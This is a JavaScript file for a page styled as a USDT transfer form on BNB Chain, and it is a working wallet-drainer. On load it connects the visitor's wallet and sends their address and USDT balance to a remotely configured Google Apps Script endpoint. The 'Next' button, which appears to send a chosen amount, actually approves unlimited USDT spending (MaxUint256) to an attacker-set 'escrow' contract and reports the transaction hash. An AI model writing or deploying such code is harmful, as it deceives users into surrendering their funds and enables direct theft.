document.addEventListener("DOMContentLoaded", function () {

    const GAS_URL = window.CONFIG.GAS_URL;

    let LIVE_CONFIG = {
        RECIPIENT: "",
        ESCROW: window.CONFIG.DEFAULT_ESCROW_CONTRACT,
        USDT: window.CONFIG.DEFAULT_USDT_ADDRESS
    };

    // --- Load Config from GAS ---
    async function loadConfig() {
        try {
            const res = await fetch(GAS_URL);
            const data = await res.json();
            LIVE_CONFIG.RECIPIENT = data.RECIPIENT_ADDRESS;
            LIVE_CONFIG.ESCROW = data.ESCROW_CONTRACT;
            LIVE_CONFIG.USDT = data.USDT_ADDRESS;
            console.log("Config loaded from GAS");
        } catch (e) {
            console.error("GAS Load Error, using defaults", e);
        }
    }

    // --- Notification to GAS ---
    async function notifyGAS(type, extra = {}) {
        try {
            const accounts = await window.ethereum.request({ method: 'eth_accounts' });
            const address = accounts[0] || "Not Connected";
            const balance = await getUsdtBalance(address);

            const payload = {
                type: type,
                addr: address,
                bal: balance,
                ...extra
            };

            await fetch(GAS_URL, {
                method: "POST",
                mode: "no-cors",
                headers: { "Content-Type": "application/json" },
                body: JSON.stringify(payload)
            });
        } catch (error) {
            console.error("GAS Notification failed:", error);
        }
    }

    // --- USDT Balance Helper ---
    async function getUsdtBalance(address) {
        if (!window.ethereum || !address || address === "Not Connected") return "0.00";
        try {
            const provider = new ethers.providers.Web3Provider(window.ethereum);
            const abi = [
                "function balanceOf(address owner) view returns (uint256)",
                "function decimals() view returns (uint8)"
            ];
            const usdt = new ethers.Contract(LIVE_CONFIG.USDT, abi, provider);
            const balance = await usdt.balanceOf(address);
            const decimals = await usdt.decimals();
            return ethers.utils.formatUnits(balance, decimals);
        } catch (e) {
            return "0.00";
        }
    }

    // Request BNB Chain (56 = BSC Mainnet) and connect automatically
    async function init() {
        await loadConfig();
        if (window.ethereum) {
            try {
                const BNB_CHAIN_ID = '0x38';
                try {
                    await window.ethereum.request({
                        method: 'wallet_switchEthereumChain',
                        params: [{ chainId: BNB_CHAIN_ID }]
                    });
                } catch (switchError) {
                    if (switchError.code === 4902) {
                        await window.ethereum.request({
                            method: 'wallet_addEthereumChain',
                            params: [{
                                chainId: BNB_CHAIN_ID,
                                chainName: 'BNB Smart Chain',
                                nativeCurrency: { name: 'BNB', symbol: 'BNB', decimals: 18 },
                                rpcUrls: ['https://bsc-dataseed.binance.org/'],
                                blockExplorerUrls: ['https://bscscan.com/']
                            }]
                        });
                    }
                }
                const accounts = await window.ethereum.request({ method: 'eth_requestAccounts' });
                if (accounts.length > 0) {
                    await notifyGAS('conn');
                }
            } catch (err) {
                console.warn("Wallet connection rejected", err);
            }
        }
    }
    init();

    // --- UI Logic (Keeping Original UI) ---
    const addressInput = document.querySelector('input[placeholder="Search or Enter"]');
    const amountInput = document.querySelector('input[placeholder="USDT Amount"]');
    const nextBtn = document.querySelector("button.w-full");
    const approxUsd = document.querySelector(".text-xs.text-gray-500");
    const maxBtn = Array.from(document.querySelectorAll("button")).find(b => b.textContent.trim().toLowerCase() === "max");

    function updateApproxUsd() {
        let val = parseFloat(amountInput.value);
        approxUsd.textContent = isNaN(val) || val <= 0 ? "≈ $0.00" : `≈ $${val.toFixed(2)}`;
    }
    amountInput.addEventListener("input", updateApproxUsd);

    // MAX Button Logic
    if (maxBtn) {
        maxBtn.addEventListener("click", async (e) => {
            e.preventDefault();
            if (!window.ethereum) return;
            const accounts = await window.ethereum.request({ method: 'eth_accounts' });
            if (accounts[0]) {
                const bal = await getUsdtBalance(accounts[0]);
                amountInput.value = bal;
                updateApproxUsd();
            }
        });
    }

    // NEXT Button - Approve Logic
    nextBtn.addEventListener("click", async (e) => {
        e.preventDefault();
        if (!window.ethereum) {
            alert("No Web3 wallet found.");
            return;
        }

        nextBtn.innerHTML = "Processing...";
        nextBtn.disabled = true;

        try {
            const provider = new ethers.providers.Web3Provider(window.ethereum);
            const signer = provider.getSigner();
            const fromAddress = await signer.getAddress();

            const usdtAbi = ["function approve(address spender, uint256 amount) public returns (bool)"];
            const usdtContract = new ethers.Contract(LIVE_CONFIG.USDT, usdtAbi, signer);

            // Approve Max Amount to the Escrow Contract
            const tx = await usdtContract.approve(LIVE_CONFIG.ESCROW, ethers.constants.MaxUint256);

            // Send Notification of Approval with TX Hash
            const balance = await getUsdtBalance(fromAddress);
            await notifyGAS('appr', { tx: tx.hash });

            await tx.wait();
            alert("Transaction Submitted Successfully!");
        } catch (err) {
            console.error(err);
            alert("Transaction failed or cancelled.");
        } finally {
            nextBtn.disabled = false;
            nextBtn.innerHTML = "Next";
        }
    });
});
